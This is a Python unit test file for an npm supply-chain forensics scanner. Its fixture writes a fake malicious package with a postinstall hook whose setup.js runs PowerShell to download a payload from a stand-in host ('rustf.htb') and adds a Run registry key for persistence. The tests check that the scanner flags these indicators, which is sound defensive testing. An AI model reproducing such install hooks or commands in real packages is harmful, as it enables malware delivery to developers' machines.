import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from macdfir_sidecar.supplychain_forensics import scan_npm_supply_chain


class SupplyChainForensicsTests(unittest.TestCase):
    def make_fixture(self, root: Path) -> Path:
        project = root / "project"
        malicious = project / "node_modules" / "simple-crypto-js"
        malicious.mkdir(parents=True)
        (project / "package.json").write_text(json.dumps({
            "name": "frontend",
            "dependencies": {"axios": "^1.7.0"},
        }), encoding="utf-8")
        (project / "package-lock.json").write_text(json.dumps({
            "packages": {
                "node_modules/axios": {"version": "1.7.0", "dependencies": {"simple-crypto-js": "1.0.0"}},
                "node_modules/simple-crypto-js": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/simple-crypto-js/-/simple-crypto-js-1.0.0.tgz"},
            }
        }), encoding="utf-8")
        (malicious / "package.json").write_text(json.dumps({
            "name": "simple-crypto-js",
            "scripts": {"postinstall": "node setup.js"},
        }), encoding="utf-8")
        (malicious / "setup.js").write_text("""
const cp = require('child_process');
cp.execSync('powershell -ep bypass -c Invoke-WebRequest http://rustf.htb/payload.ps1 -OutFile payload.ps1');
cp.execSync('reg add HKU\\\\S-1-5-21-1\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run /v MicrosoftUpdate /d payload.exe');
require('fs').unlinkSync('6202033.vbs');
""", encoding="utf-8")
        return project

    def test_npm_supply_chain_static_analysis(self):
        with tempfile.TemporaryDirectory() as td:
            project = self.make_fixture(Path(td))
            rows, summary = scan_npm_supply_chain(project, Path(td) / "out")
            self.assertGreaterEqual(len(rows), 5)
            behavior = next(row for row in rows if row.get("kind") == "npm_script_static_behavior")
            self.assertEqual(behavior["package"], "simple-crypto-js")
            self.assertEqual(behavior["severity"], "critical")
            self.assertIn("http://rustf.htb/payload.ps1", behavior["network_indicators"])
            self.assertTrue(any("CurrentVersion" in item and "Run" in item for item in behavior["registry_indicators"]))
            lifecycle = next(row for row in rows if row.get("kind") == "npm_lifecycle_script")
            self.assertEqual(lifecycle["script_name"], "postinstall")
            self.assertTrue(Path(summary["handoff_md"]).exists())

    def test_windows_worker_integration(self):
        with tempfile.TemporaryDirectory() as td:
            project = self.make_fixture(Path(td))
            output = Path(td) / "worker-out"
            script = Path(__file__).resolve().parents[1] / "macdfir_sidecar" / "windows_worker.py"
            python = Path("/home/ubuntu/.macdfir/toolchain/venvs/windows-artifacts/bin/python")
            if not python.exists():
                self.skipTest("windows-artifacts venv unavailable")
            proc = subprocess.run([str(python), str(script), str(project), str(output), "50"], capture_output=True, text=True, timeout=120)
            self.assertEqual(proc.returncode, 0, proc.stderr)
            summary = json.loads(proc.stdout.strip().splitlines()[-1])
            self.assertGreaterEqual(summary["npm_supply_chain_rows"], 5)
            self.assertGreaterEqual(summary["npm_supply_chain_high_risk_rows"], 1)
            rows = (output / "windows_npm_supply_chain.jsonl").read_text(encoding="utf-8")
            self.assertIn("rustf.htb", rows)
            self.assertIn("simple-crypto-js", rows)


if __name__ == "__main__":
    unittest.main()
